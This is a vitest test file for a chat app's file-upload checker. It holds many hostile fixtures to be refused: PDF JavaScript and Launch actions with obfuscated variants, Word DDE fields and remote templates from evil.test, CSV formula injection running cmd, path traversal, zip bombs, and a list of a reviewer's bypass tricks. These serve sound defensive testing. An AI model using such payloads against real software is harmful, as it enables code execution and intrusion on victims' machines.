/** Slice 14.4a: what a chat file may be, by its own bytes, and how it is named (docs/PHASE_14.md). */
import { readFileSync } from "node:fs";
import { deflateSync } from "node:zlib";

import { describe, expect, it } from "vitest";

import {
  chatFileLabel,
  checkChosenDocument,
  cleanFileName,
  readChatFile,
  voiceTime,
} from "@/lib/chat-files";
import { packStoredZip } from "@/server/people/import/zip-guard";
import { zipFiles } from "@/server/reports/zip";
import { checkChatFile, checkSmallPhoto } from "@/server/chat/file-check";
import { Room } from "@/server/chat/file-check-room";
import { checkInThread } from "@/server/chat/file-check-thread";

import { checkerModule, OUT } from "../../scripts/build-chat-checker.mjs";
import { jpeg, png, sound, webp } from "./fixtures/chat-files";

const bytes = (text: string) => new Uint8Array(Buffer.from(text, "latin1"));
const ok = async (kind: "photo" | "document" | "voice", ext: string, b: Uint8Array) =>
  (await checkChatFile(kind, ext, b)).ok;

describe("documents by name", () => {
  it.each([
    ["Rota.pdf", "pdf"],
    ["Site list.XLSX", "xlsx"],
    ["notes.txt", "txt"],
  ])("%s may be chosen", async (name, ext) => {
    expect(checkChosenDocument({ name, size: 10 })).toMatchObject({ ok: true, ext });
  });

  it("says what to save an old Office file as", async () => {
    const old = checkChosenDocument({ name: "Letter.doc", size: 10 });
    expect(old).toEqual({ ok: false, message: expect.stringContaining("save it as .docx") });
  });

  it.each([
    "a.html",
    "a.svg",
    "a.exe",
    "a.zip",
    "a.js",
    "a.docm",
    "a.xlsb",
    "a.pdf.exe",
    "a",
    ".pdf.scr",
  ])("%s is refused", async (name) =>
    expect(checkChosenDocument({ name, size: 10 }).ok).toBe(false),
  );

  it("refuses an empty file and one over 10 MB", async () => {
    expect(checkChosenDocument({ name: "a.pdf", size: 0 }).ok).toBe(false);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 }).ok).toBe(true);
    expect(checkChosenDocument({ name: "a.pdf", size: 10 * 1024 * 1024 + 1 })).toEqual({
      ok: false,
      message: "That file is over 10 MB. Send a smaller copy, or split it in parts.",
    });
  });
});

describe("file names", () => {
  it.each([
    ["C:\\Users\\Ada\\Rota.pdf", "pdf", "Rota.pdf"],
    ["../../etc/passwd.txt", "txt", "passwd.txt"],
    ["\u202Efdp.exe.pdf", "pdf", "fdp.exe.pdf"],
    ["a\u200b\u0000\n b.csv", "csv", "a b.csv"],
    ['<img src=x onerror="1">.pdf', "pdf", "img src=x onerror=1.pdf"],
    ["...hidden.pdf", "pdf", "hidden.pdf"],
    [".pdf", "pdf", "Document.pdf"],
    ["Ọdún tuntun.pdf", "pdf", "Ọdún tuntun.pdf"],
    ["report.pdf", "docx", "report.pdf.docx"],
  ])("%j as %s is %j", async (raw, ext, name) => expect(cleanFileName(raw, ext)).toBe(name));

  it("keeps the extension on a very long name", async () => {
    const name = cleanFileName(`${"é".repeat(300)}.xlsx`, "xlsx");
    expect([...name]).toHaveLength(120);
    expect(name.endsWith(".xlsx")).toBe(true);
  });
});

describe("photos", () => {
  it("keeps the picture and drops where it was taken", async () => {
    const exif = Buffer.concat([
      Buffer.from([0xff, 0xe1, 0, 30]),
      Buffer.from("Exif\0\0GPS 6.5244N 3.3792E!!!".padEnd(28).slice(0, 28), "latin1"),
    ]);
    const withPlace = new Uint8Array(Buffer.concat([jpeg.subarray(0, 2), exif, jpeg.subarray(2)]));
    const checked = await checkChatFile("photo", "jpg", withPlace);
    if (!checked.ok) throw new Error("refused");
    expect(Buffer.from(checked.bytes).includes("GPS")).toBe(false);
    expect([checked.width, checked.height]).toEqual([32, 24]);
  });

  it("takes PNG and WebP", async () => {
    expect(await ok("photo", "png", png)).toBe(true);
    expect(await ok("photo", "webp", webp)).toBe(true);
  });

  it("refuses anything that isn't the picture it was announced as", async () => {
    expect(await ok("photo", "png", jpeg)).toBe(false);
    expect(await ok("photo", "jpg", bytes("<svg onload=alert(1)>"))).toBe(false);
    expect(await ok("photo", "jpg", jpeg.subarray(0, jpeg.length - 40))).toBe(false);
    expect(await ok("photo", "gif", bytes("GIF89a"))).toBe(false);
  });

  it("refuses a picture that says it is enormous", async () => {
    const huge = Buffer.from(jpeg);
    const frame = huge.indexOf(Buffer.from([0xff, 0xc0]));
    huge.writeUInt16BE(65_000, frame + 5);
    huge.writeUInt16BE(65_000, frame + 7);
    expect(await ok("photo", "jpg", new Uint8Array(huge))).toBe(false);
  });

  it("takes a small picture, and nothing else in its place", async () => {
    expect(checkSmallPhoto(webp)?.ext).toBe("webp");
    expect(checkSmallPhoto(bytes("%PDF-1.7"))).toBeNull();
    expect(checkSmallPhoto(new Uint8Array(65_537))).toBeNull();
  });
});

describe("voice notes", () => {
  it("takes sound from both kinds of recorder", async () => {
    expect(await ok("voice", "m4a", sound.m4a)).toBe(true);
    expect(await ok("voice", "m4a", sound.fragmented)).toBe(true);
    expect(await ok("voice", "webm", sound.webm)).toBe(true);
  });

  it("refuses a film, and one kind named as the other", async () => {
    expect(await ok("voice", "m4a", sound.film)).toBe(false);
    expect(await ok("voice", "webm", sound.filmWebm)).toBe(false);
    expect(await ok("voice", "webm", sound.m4a)).toBe(false);
    expect(await ok("voice", "m4a", sound.webm)).toBe(false);
  });

  it("refuses something hidden behind the sound", async () => {
    const joined = Buffer.concat([sound.m4a, Buffer.from("<script>alert(1)</script>")]);
    expect(await ok("voice", "m4a", new Uint8Array(joined))).toBe(false);
  });
});

const pdf = (body: string) => bytes(`%PDF-1.7\n${body}\ntrailer <</Root 1 0 R>>\n%%EOF`);

describe("PDF", () => {
  const packed = (objects: string) => {
    const data = deflateSync(Buffer.from(objects)).toString("latin1");
    return pdf(
      `5 0 obj <</Type /ObjStm /N 1 /First 4 /Filter /FlateDecode /Length ${data.length}>>\nstream\n${data}\nendstream endobj`,
    );
  };

  it("takes a plain one, whatever its pictures hold", async () => {
    expect(
      await ok(
        "document",
        "pdf",
        pdf("1 0 obj <</Type /Catalog /OpenAction [2 0 R /Fit]>> endobj"),
      ),
    ).toBe(true);
    expect(
      await ok(
        "document",
        "pdf",
        pdf("1 0 obj <</Length 14>>\nstream\nx /JS y /Launched\nendstream endobj"),
      ),
    ).toBe(true);
    expect(await ok("document", "pdf", packed("1 0 <</Type /Catalog>>"))).toBe(true);
  });

  it.each([
    "<</S /JavaScript /JS (app.alert(1))>>",
    "<</S /J#61vaScript>>",
    "<</S /Launch /F (cmd.exe)>>",
    "<</Type /EmbeddedFile>>",
    "<</Subtype /RichMedia>>",
    "<</AcroForm <</XFA 3 0 R>>>>",
  ])("refuses %s, packed or not", async (object) => {
    expect(await ok("document", "pdf", pdf(`1 0 obj ${object} endobj`))).toBe(false);
    expect(await ok("document", "pdf", packed(`1 0 ${object}`))).toBe(false);
  });

  it("refuses a locked one and says why", async () => {
    expect(await checkChatFile("document", "pdf", pdf("<</Encrypt 9 0 R>>"))).toEqual({
      ok: false,
      message: expect.stringContaining("password"),
    });
  });

  it("refuses one cut short, and another file named .pdf", async () => {
    expect(await ok("document", "pdf", bytes("%PDF-1.7\n1 0 obj"))).toBe(false);
    expect(await ok("document", "pdf", bytes("MZ\u0090 %PDF-1.7 %%EOF"))).toBe(false);
  });
});

const MAIN = {
  docx: "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
  xlsx: "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
  pptx: "application/vnd.openxmlformats-officedocument.presentationml.presentation.main+xml",
};
const MAIN_PART = {
  docx: "word/document.xml",
  xlsx: "xl/workbook.xml",
  pptx: "ppt/presentation.xml",
};
function office(
  ext: keyof typeof MAIN,
  parts: Record<string, string | Uint8Array> = {},
  type: string = MAIN[ext],
) {
  const all = {
    "[Content_Types].xml": `<Types><Override PartName="/${MAIN_PART[ext]}" ContentType="${type}"/></Types>`,
    ...parts,
  };
  return packStoredZip(
    new Map(
      Object.entries(all).map(([n, c]) => [
        n,
        typeof c === "string" ? new Uint8Array(Buffer.from(c)) : c,
      ]),
    ),
  );
}
/** A clean Excel file whose sheet unpacks to this many bytes from a few KB. */
function deflatedOffice(size: number): Uint8Array {
  const packed = zipFiles(
    [
      {
        name: "zContent_Typesz.xml",
        content: `<Types><Override PartName="/xl/workbook.xml" ContentType="${MAIN.xlsx}"/></Types>`,
      },
      { name: "sheet.xml", content: new Uint8Array(size) },
    ],
    "2026-12-23",
  );
  // The name an Office file needs has brackets, which our own zips never do.
  const text = Buffer.from(packed).toString("latin1");
  return new Uint8Array(
    Buffer.from(text.replaceAll("zContent_Typesz", "[Content_Types]"), "latin1"),
  );
}
const rel = (type: string, target: string, mode = 'TargetMode="External"') =>
  `<Relationships><Relationship Id="r1" Type="http://x/relationships/${type}" Target="${target}" ${mode}/></Relationships>`;

describe("Word, Excel and PowerPoint", () => {
  it("takes plain ones, ordinary links, a chart's table and printer settings", async () => {
    expect(
      await ok(
        "document",
        "docx",
        office("docx", {
          "word/_rels/document.xml.rels": rel("hyperlink", "https://example.com/import"),
        }),
      ),
    ).toBe(true);
    expect(
      await ok(
        "document",
        "docx",
        office("docx", {
          "word/document.xml": '<w:instrText> HYPERLINK "https://a.test/link" </w:instrText>',
        }),
      ),
    ).toBe(true);
    expect(
      await ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/printerSettings/printerSettings1.bin": "x",
          "xl/externalLinks/_rels/externalLink1.xml.rels": rel("externalLinkPath", "Other.xlsx"),
        }),
      ),
    ).toBe(true);
    expect(
      await ok(
        "document",
        "pptx",
        office("pptx", { "ppt/embeddings/Sheet1.xlsx": office("xlsx") }),
      ),
    ).toBe(true);
  });

  it.each<[string, Record<string, string | Uint8Array>]>([
    ["a macro", { "word/vbaProject.bin": "x" }],
    ["a renamed macro", { "word/media/a.bin": "x" }],
    ["ActiveX", { "word/activeX/activeX1.xml": "x" }],
    ["an OLE object", { "word/embeddings/oleObject1.bin": "x" }],
    ["another kind of file inside", { "word/embeddings/tool.pdf": "x" }],
    ["a program", { "word/media/run.exe": "x" }],
    ["a web page inside", { "word/afchunk.html": "<html>" }],
    [
      "a macro in the file inside",
      { "word/embeddings/a.xlsx": office("xlsx", { "xl/vbaProject.bin": "x" }) },
    ],
    [
      "a template from outside",
      { "word/_rels/settings.xml.rels": rel("attachedTemplate", "https://evil.test/a.dotm") },
    ],
    [
      "a picture from outside",
      { "word/_rels/document.xml.rels": rel("image", "https://evil.test/a.png") },
    ],
    [
      "a target written in codes",
      {
        "word/_rels/document.xml.rels": rel(
          "image",
          "https://evil.test/a",
          'TargetMode="&#x45;xternal"',
        ),
      },
    ],
    [
      "a prefixed element",
      {
        "word/_rels/document.xml.rels": rel("image", "//evil.test").replace(
          "<Relationship ",
          "<p:Relationship ",
        ),
      },
    ],
    ["a script link", { "word/_rels/document.xml.rels": rel("hyperlink", "javascript:alert(1)") }],
    [
      "a DDE field in pieces",
      {
        "word/document.xml":
          "<w:instrText>DDE</w:instrText><w:instrText>AUTO c:\\cmd</w:instrText>",
      },
    ],
    [
      "a simple field",
      { "word/header1.xml": '<w:fldSimple w:instr="INCLUDEPICTURE http://evil.test/a"/>' },
    ],
  ])("refuses %s", async (_, parts) => {
    const answer = await checkChatFile("document", "docx", office("docx", parts));
    expect(answer).toMatchObject({ message: expect.stringContaining("holds a macro") });
  });

  it("refuses data connections and DDE links in Excel", async () => {
    expect(
      await ok("document", "xlsx", office("xlsx", { "xl/connections.xml": "<connections/>" })),
    ).toBe(false);
    expect(
      await ok(
        "document",
        "xlsx",
        office("xlsx", {
          "xl/externalLinks/externalLink1.xml": "<externalLink><ddeLink/></externalLink>",
        }),
      ),
    ).toBe(false);
  });

  it("refuses a macro type, one kind named as another, and any other zip", async () => {
    expect(
      await ok(
        "document",
        "docx",
        office("docx", {}, "application/vnd.ms-word.document.macroEnabled.main+xml"),
      ),
    ).toBe(false);
    expect(await ok("document", "docx", office("xlsx"))).toBe(false);
    expect(await ok("document", "docx", packStoredZip(new Map([["a.txt", bytes("a")]])))).toBe(
      false,
    );
    expect(await ok("document", "docx", bytes("\u00d0\u00cf\u0011\u00e0 old"))).toBe(false);
  });

  it("refuses one that unpacks to far too much", async () => {
    const bomb = office("docx", { "word/document.xml": "a" });
    // The size each part says it has is read before anything is unpacked.
    const b = Buffer.from(bomb);
    for (
      let i = b.indexOf("PK\u0001\u0002", 0, "latin1");
      i >= 0;
      i = b.indexOf("PK\u0001\u0002", i + 4, "latin1")
    )
      b.writeUInt32LE(300 * 1024 * 1024, i + 24);
    expect(await checkChatFile("document", "docx", new Uint8Array(b))).toEqual({
      ok: false,
      message: expect.stringContaining("unpacks"),
    });
  });
});

/** The reviewer's examples (security review of 770db82), each accepted before it. */
describe("ways round the check", () => {
  const flate = (text: string) => deflateSync(Buffer.from(text, "latin1")).toString("latin1");
  const script = "<</S/JavaScript/JS(app.alert(1))>>";
  const stream = (dict: string, data: string, word = "stream\n") =>
    `5 0 obj <<${dict}>>\n${word}${data}\nendstream endobj`;
  const objects = "/N 1 /First 4 /Filter/FlateDecode";

  it.each<[string, string]>([
    ["a comment that says stream", `%stream\n1 0 obj ${script} endobj\n%endstream`],
    ["a script inside a picture's bytes", stream("/Length 9", `x 1 0 obj ${script} endobj`)],
    [
      "a space after the word stream",
      stream(`/Type/ObjStm ${objects}`, flate(`1 0 ${script}`), "stream \n"),
    ],
    ["packed objects without their type", stream(objects, flate(`1 0 ${script}`))],
    [
      "a comment inside what is said",
      stream(`/N 1 /First 4 %>>stream\n/Filter/FlateDecode`, flate(`1 0 ${script}`)),
    ],
    [
      "the first object given elsewhere",
      stream("/N 1 /First 9 0 R /Filter/FlateDecode", flate(`1 0 ${script}`)),
    ],
    ["a predictor", stream(`${objects} /DecodeParms<</Predictor 12>>`, flate("anything"))],
    ["two filters", stream("/N 1 /First 4 /Filter[/ASCIIHexDecode/FlateDecode]", "00>")],
    [
      "one cut short after a false end",
      stream(objects, `${flate(`1 0 ${"x".repeat(500)}${script}`).slice(0, 20)}\nendstream`),
    ],
    ["a short name among packed objects", stream(objects, flate("1 0 <</S/Any/JS(x)>>"))],
    [
      "a word after stream",
      stream(`/Type/ObjStm ${objects}`, flate(`1 0 ${script}`), "stream x\n"),
    ],
    ["no line after stream", stream(`/Type/ObjStm ${objects}`, flate(`1 0 ${script}`), "stream")],
    [
      "elsewhere, and a predictor",
      stream("/N 1 /First 9 0 R /DecodeParms 8 0 R /Filter/FlateDecode", flate("x")),
    ],
    [
      "elsewhere, and padded",
      stream(
        "/N 1 /First 9 0 R /Filter/FlateDecode",
        flate(`1 0 ${" ".repeat(5 * 1024 * 1024)}${script}`),
      ),
    ],
    [
      "a false stream in its own words",
      stream(
        `/N 1 /First 4 /X(>>\nstream\nab\nendstream) /DecodeParms 8 0 R /Filter/FlateDecode`,
        flate("x"),
      ),
    ],
    [
      "one begun in a comment",
      `% 5 0 obj <</N 1 /First 4 /X(\n/Y 1>>\nstream\nab\nendstream\n)/DecodeParms 8 0 R /Filter/FlateDecode>>\nstream\n${flate("x")}\nendstream`,
    ],
    [
      "one inside a picture's bytes",
      stream(
        "/Subtype/Image",
        `9 0 obj <</Type/ObjStm ${objects} /DecodeParms 8 0 R>>\nstream\nxx`,
      ),
    ],
    ["packed objects that don't begin as such", stream(objects, flate("BT /F1 12 Tf"))],
    ["a form that sends itself", "1 0 obj <</S/Submit#46orm>> endobj"],
    ["a sound that runs a script", "1 0 obj <</S/Rendition/JS(x)>> endobj"],
  ])("PDF: %s", async (_, body) => expect(await ok("document", "pdf", pdf(body))).toBe(false));

  it("PDF: an outline before a colour profile is no reason to refuse", async () => {
    const body = `1 0 obj <</Type/Outlines /First 5 0 R /Last 6 0 R>> endobj\n${stream("/N 3 /Filter/FlateDecode", flate("a colour profile"))}\n${stream("/Filter/DCTDecode /DecodeParms<</ColorTransform 0>>", "\u00ff\u00d8 picture")}`;
    expect(await ok("document", "pdf", pdf(body))).toBe(true);
  });

  const outside = (name: string) =>
    `<${name}s><${name} Id="a" Type="http://x/attachedTemplate" Target="https://evil.test/a.dotm" TargetMode="External"/></${name}s>`;
  it.each<[string, Record<string, string | Uint8Array>]>([
    [
      "a prefix of 41 letters",
      { "word/_rels/settings.xml.rels": outside(`${"p".repeat(41)}:Relationship`) },
    ],
    ["a prefix in other letters", { "word/_rels/settings.xml.rels": outside("ọ̀rọ̀:Relationship") }],
    [
      "a field in a part elsewhere",
      { "extra/story.xml": "<w:instrText>DDEAUTO c:\\cmd</w:instrText>" },
    ],
    ["a field in deeper folders", { "word/a/b/c.xml": "<ọ:instrText>DDE x</ọ:instrText>" }],
    [
      "a file inside that isn't where it says",
      { "word/_rels/document.xml.rels": rel("package", "media/tool.dat", "") },
    ],
  ])("Word: %s", async (_, parts) => {
    expect(await checkChatFile("document", "docx", office("docx", parts))).toMatchObject({
      message: expect.stringContaining("holds a macro"),
    });
  });

  it.each<[string, Record<string, string>]>([
    [
      "entities of its own",
      {
        "word/_rels/document.xml.rels": `<!DOCTYPE a [<!ENTITY e "External">]>${rel("image", "x", 'TargetMode="&e;"')}`,
      },
    ],
    [
      "another way of writing letters",
      { "word/header1.xml": '<?xml version="1.0" encoding="UTF-7"?><a/>' },
    ],
    ["CDATA", { "word/a.xml": "<w:instrText><![CDATA[DDEAUTO x]]></w:instrText>" }],
    [
      "a long first line",
      { "word/a.xml": `<?xml version="1.0"${" ".repeat(300)}encoding="UTF-7"?><a/>` },
    ],
    ["letters of its own", { "word/a.xml": "<w:instrText>&dde; x</w:instrText>" }],
    ["a tag left open", { "word/a.xml": "<w:instrText>x</w:instrText><a" }],
  ])("Word: %s can't be read the same everywhere", async (_, parts) => {
    expect(await checkChatFile("document", "docx", office("docx", parts))).toMatchObject({
      message: expect.stringContaining("made in a way"),
    });
  });

  const template = (target: string, type = "attachedTemplate") => ({
    "word/settings.xml": '<w:settings><w:attachedTemplate r:id="rId1"/></w:settings>',
    "word/_rels/settings.xml.rels": `<Relationships><Relationship Id="rId1" Type="http://x/${type}" Target="${target}" TargetMode="External"/></Relationships>`,
  });
  const LOCAL = [
    "file:///C:\\Users\\Ngozi%20B\\AppData\\Roaming\\Microsoft\\Templates\\Letterhead.dotx",
    "file:///C:/Letters/Head.dotx",
    "D:\\Letters\\Caf%C3%A9 &amp; co.dotx",
    "Normal.dotm",
    "file:///Users/ngozi/Library/Group%20Containers/UBF8T346G9.Office/Letterhead.dotx",
  ];
  const FETCHED = [
    "https://evil.test/a.dotm",
    "HTTP://evil.test/a.dotm",
    "ftp://evil.test/a.dotm",
    "\\\\server\\share\\a.dotm",
    "//server/share/a.dotm",
    "\\\\?\\UNC\\server\\a.dotm",
    "file://server/share/a.dotm",
    "file:////server/share/a.dotm",
    "file:///\\\\server\\share\\a.dotm",
    "file:\\\\server\\a.dotm",
    "ms-word:ofe|u|https://evil.test/a",
    "mhtml:C:\\a.dotm",
    "http%3A%2F%2Fevil.test%2Fa",
    "%5C%5Cserver%5Ca.dotm",
    "%255C%255Cserver",
    "\uff3c\uff3cserver\uff3ca.dotm",
    "http&#58;//evil.test/a",
    "C:\\a%0Ab.dotm",
    "%E0%A4%A",
    "../a.dotm",
    "file:///Volumes/Shared/a.dotm",
    "file:///Users/../Volumes/Shared/a.dotm",
    "file:///Users/ngozi/%2E%2E/%2E%2E/Volumes/a.dotm",
    "file:///Users//server/a.dotm",
    "file:///Users/ngozi%2Fa.dotm",
    "file:////Users/ngozi/a.dotm",
    "file://Users/ngozi/a.dotm",
    "file:///net/server/a.dotm",
    "/Users/ngozi/a.dotm",
    "",
  ];
  it.each(LOCAL)("Word: made from a template kept at %s passes", async (target) => {
    expect(await ok("document", "docx", office("docx", template(target)))).toBe(true);
  });
  it.each(FETCHED)("Word: a template at '%s' is refused, whatever it is called", async (target) => {
    expect(await ok("document", "docx", office("docx", template(target)))).toBe(false);
    expect(await ok("document", "docx", office("docx", template(target, "hyperlink")))).toBe(false);
  });
  it("Word: a template under a link's name is judged as a template; a link is still a link", async () => {
    expect(await ok("document", "docx", office("docx", template(LOCAL[1]!, "hyperlink")))).toBe(
      true,
    );
    const link = {
      ...template("https://example.com/map", "hyperlink"),
      "word/settings.xml": "<w:settings/>",
    };
    expect(await ok("document", "docx", office("docx", link))).toBe(true);
  });
  it("Word: a template with no address, or two under one name, is refused", async () => {
    const two = template(LOCAL[1]!);
    two["word/_rels/settings.xml.rels"] = two["word/_rels/settings.xml.rels"].replace(
      "</Relationships>",
      '<Relationship Id="RID1" Type="http://x/hyperlink" Target="https://evil.test/a" TargetMode="External"/></Relationships>',
    );
    expect(await ok("document", "docx", office("docx", two))).toBe(false);
    const none = { "word/settings.xml": two["word/settings.xml"] };
    expect(await ok("document", "docx", office("docx", none))).toBe(false);
  });

  it("Word: words under another ending", async () => {
    const parts = {
      "[Content_Types].xml": `<Types><Override PartName="/word/document.foo" ContentType="${MAIN.docx}"/></Types>`,
      "word/document.foo": "<w:instrText>DDEAUTO x</w:instrText>",
    };
    expect(await ok("document", "docx", office("docx", parts))).toBe(false);
  });

  it("Word: the main part somewhere else, or twice", async () => {
    const types = (...parts: string[]) => ({
      "[Content_Types].xml": `<Types>${parts.map((p) => `<Override PartName="${p}" ContentType="${MAIN.docx}"/>`).join("")}</Types>`,
    });
    expect(await ok("document", "docx", office("docx", types("/word/document.xml")))).toBe(true);
    expect(await ok("document", "docx", office("docx", types("/other/document.xml")))).toBe(false);
    expect(
      await ok("document", "docx", office("docx", types("/word/document.xml", "/word/two.xml"))),
    ).toBe(false);
  });

  it("Excel: a link to another workbook only where it is read", async () => {
    const links = (target: string) =>
      office("xlsx", { "xl/_rels/workbook.xml.rels": rel("externalLink", target, "") });
    expect(await ok("document", "xlsx", links("externalLinks/externalLink1.xml"))).toBe(true);
    expect(await ok("document", "xlsx", links("/hidden/link.xml"))).toBe(false);
  });

  it("PowerPoint: a chart's table is one that was checked", async () => {
    const parts = {
      "ppt/charts/_rels/chart1.xml.rels": rel("package", "../embeddings/Sheet1.xlsx", ""),
      "ppt/embeddings/Sheet1.xlsx": office("xlsx"),
    };
    expect(await ok("document", "pptx", office("pptx", parts))).toBe(true);
  });

  it("CSV: a cell that starts a program", async () => {
    for (const cell of [
      "=cmd|'/c calc'!A0",
      "\"=cmd|' /c a,b'!A0\"",
      " @SUM(1)|x!y",
      "-cmd|'/c calc'!A1",
      "+cmd|' /c calc'!A1",
    ]) {
      expect(await ok("document", "csv", bytes(`Name,Site\nAda,${cell}\n`)), cell).toBe(false);
      expect(await ok("document", "csv", bytes(`${cell}\n`)), cell).toBe(false);
    }
    for (const line of ["a|b|c!", "=SUM(A1:A3),b", "-5|x!", "+2348012345678|Ada!", "=A1\nb|c!"]) {
      expect(await ok("document", "csv", bytes(`${line}\n`)), line).toBe(true);
    }
  });
});

describe("a voice note and nothing beside it", () => {
  const box = (type: string, body: string) => {
    const b = Buffer.alloc(8 + body.length);
    b.writeUInt32BE(b.length, 0);
    b.write(type + body, 4, "latin1");
    return b;
  };
  const words = (checked: Awaited<ReturnType<typeof checkChatFile>>) =>
    checked.ok ? Buffer.from(checked.bytes).toString("latin1") : "refused";

  it("MP4: what a recorder may add is blanked, and nothing moves", async () => {
    for (const type of ["free", "skip", "udta", "uuid", "meta"]) {
      const with_ = new Uint8Array(Buffer.concat([sound.m4a, box(type, "+06.5244+003.3792/")]));
      const checked = await checkChatFile("voice", "m4a", with_);
      expect(words(checked), type).not.toContain("+06.5244");
      expect(checked.ok && checked.bytes.length, type).toBe(with_.length);
    }
  });

  it("MP4: anything else is refused", async () => {
    for (const type of ["emsg", "abcd", "moov"]) {
      expect(
        await ok("voice", "m4a", new Uint8Array(Buffer.concat([sound.m4a, box(type, "x")]))),
        type,
      ).toBe(false);
    }
  });

  it("WebM: tags and titles are blanked, attachments and what follows are refused", async () => {
    const b = Buffer.from(sound.webm);
    // The segment made one of unknown length, as a browser records it, so parts can be added.
    const at = b.indexOf(Buffer.from([0x18, 0x53, 0x80, 0x67])) + 4;
    b.fill(0xff, at, at + 8);
    b[at] = 0x01;
    const tags = Buffer.concat([
      Buffer.from([0x12, 0x54, 0xc3, 0x67, 0x92]),
      Buffer.from("+06.5244+003.3792/"),
    ]);
    const tagged = await checkChatFile("voice", "webm", new Uint8Array(Buffer.concat([b, tags])));
    expect(tagged.ok).toBe(true);
    expect(words(tagged)).not.toMatch(/\+06|Lavf/);
    const attached = Buffer.concat([b, Buffer.from([0x19, 0x41, 0xa4, 0x69, 0x81, 0x00])]);
    expect(await ok("voice", "webm", new Uint8Array(attached))).toBe(false);
    expect(
      await ok("voice", "webm", new Uint8Array(Buffer.concat([b, Buffer.from("<script>")]))),
    ).toBe(false);
    expect(
      await ok("voice", "webm", new Uint8Array(Buffer.concat([Buffer.from(sound.webm), tags]))),
    ).toBe(false);
  });
});

/** At the full limits, in the thread the server uses: quickly, in little memory, and never accepted. */
describe("files made to keep the server busy", () => {
  const MB = 1024 * 1024;
  const fill = (piece: string, size: number) =>
    Buffer.from(piece.repeat(Math.ceil(size / piece.length)).slice(0, size), "latin1");
  const packedOffice = (parts: [string, Buffer][]) => {
    // Our own zips never hold a folder or a bracket: the names are put in afterwards.
    const names = parts.map(([name], i) => ({ name, stand: `z${i}`.padEnd(name.length, "z") }));
    const zip = zipFiles(
      [
        {
          name: "zContent_Typesz.xml",
          content: `<Types><Override PartName="/word/document.xml" ContentType="${MAIN.docx}"/></Types>`,
        },
        ...parts.map(([, content], i) => ({ name: names[i]!.stand, content })),
      ],
      "2026-12-23",
    );
    const b = Buffer.from(zip);
    for (const { name, stand } of [
      ...names,
      { name: "[Content_Types].xml", stand: "zContent_Typesz.xml" },
    ]) {
      for (let at = b.indexOf(stand); at >= 0; at = b.indexOf(stand, at + 1))
        b.write(name, at, "latin1");
    }
    return new Uint8Array(b);
  };
  const packedPdf = (unpacked: Buffer) => {
    const data = deflateSync(unpacked).toString("latin1");
    return pdf(
      `5 0 obj <</Type/ObjStm /N 1 /First 4 /Filter/FlateDecode>>\nstream\n${data}\nendstream endobj`,
    );
  };

  /** Read piece by piece, because one object says /First. */
  const open = (piece: string) =>
    pdf(`1 0 obj <</First 2 0 R>> endobj\n${fill(piece, 9.8 * MB).toString("latin1")}`);

  const cases: [string, "pdf" | "docx" | "csv" | "webm", () => Uint8Array][] = [
    ["a PDF of nothing but names", "pdf", () => packedPdf(fill("/a", 59 * MB))],
    [
      "one just under what may be unpacked",
      "pdf",
      () => packedPdf(Buffer.concat([Buffer.from("5 0 "), fill("/a ", 19.9 * MB)])),
    ],
    ["one in the open", "pdf", () => pdf(fill("/N/First ", 9.9 * MB).toString("latin1"))],
    ["one of nothing but streams", "pdf", () => open("stream\nx\nendstream\n")],
    ["one of comments that say stream", "pdf", () => open("%>>stream\n")],
    ["one of comments that never end a line", "pdf", () => open("%\r(")],
    ["one of brackets", "pdf", () => open("(")],
    ["one of dictionaries", "pdf", () => open("<<")],
    [
      "Word in letters of two bytes, as much as is read",
      "docx",
      () =>
        packedOffice(
          [1, 2, 3].map((n) => [
            `word/${n}.xml`,
            Buffer.concat([
              Buffer.from("<a>"),
              Buffer.from("é".repeat(4.9 * MB)),
              Buffer.from("</a>"),
            ]),
          ]),
        ),
    ],
    [
      "Word with three great lists of links",
      "docx",
      () =>
        packedOffice(
          ["a", "b", "c"].map((n) => [
            `word/_rels/${n}.xml.rels`,
            fill('<Relationship a="b"/>', 59 * MB),
          ]),
        ),
    ],
    [
      "tags that never end",
      "docx",
      () => packedOffice([["word/a.xml", fill("<instrText ", 9.9 * MB)]]),
    ],
    [
      "a tag of attributes",
      "docx",
      () =>
        packedOffice([
          ["word/a.xml", Buffer.concat([Buffer.from("<fldSimple "), fill('a="b" ', 9.9 * MB)])],
        ]),
    ],
    [
      "one endless word in a tag",
      "docx",
      () =>
        packedOffice([
          ["word/a.xml", Buffer.concat([Buffer.from("<fldSimple "), fill("a", 9.9 * MB)])],
        ]),
    ],
    [
      "quotes that never close",
      "docx",
      () => packedOffice([["word/a.xml", fill("<fldSimple a='", 9.9 * MB)]]),
    ],
    [
      "one that unpacks to 1 GB",
      "docx",
      () =>
        packedOffice(
          Array.from(
            { length: 5 },
            (_, i) => [`word/media/${i}.png`, Buffer.alloc(200 * MB)] as [string, Buffer],
          ),
        ),
    ],
    ["a sheet of bars", "csv", () => new Uint8Array(fill("=|", 9.9 * MB))],
  ];
  const harmless = new Set([
    "one just under what may be unpacked",
    "one in the open",
    "one of comments that say stream",
    "one of comments that never end a line",
    "one of brackets",
    "one of dictionaries",
    "Word in letters of two bytes, as much as is read",
    "a sheet of bars",
  ]);
  it.each(cases)("%s", { timeout: 60_000 }, async (name, ext, make) => {
    const file = make();
    const peak = process.resourceUsage().maxRSS;
    const begun = performance.now();
    const answer = await checkInThread("document", ext, file);
    expect(performance.now() - begun).toBeLessThan(2_500);
    // In KB. The file itself, one copy of it, what is unpacked, and the thread.
    expect((process.resourceUsage().maxRSS - peak) / 1024).toBeLessThan(350);
    // Plain names, however many, and a sheet of bars hold nothing that runs: only the work is limited.
    expect(answer?.checked.ok).toBe(harmless.has(name));
  });

  it("files inside share one limit for what they unpack to", async () => {
    const zeros = deflatedOffice(30 * MB);
    const parts = (n: number) =>
      Object.fromEntries(
        Array.from({ length: n }, (_, i) => [`word/embeddings/a${i}.xlsx`, zeros]),
      );
    expect(await ok("document", "docx", office("docx", parts(2)))).toBe(true);
    expect(await checkChatFile("document", "docx", office("docx", parts(4)))).toMatchObject({
      message: expect.stringContaining("unpacks"),
    });
  }, 20_000);
});

describe("the thread", () => {
  it("answers as the check does, the small photo with it", async () => {
    const photo = await checkInThread("photo", "jpg", jpeg.slice(), webp.slice());
    expect(photo?.checked).toMatchObject({ ok: true, width: 32, height: 24 });
    expect(photo?.small?.ext).toBe("webp");
    const page = await checkInThread("document", "txt", bytes("<html>"));
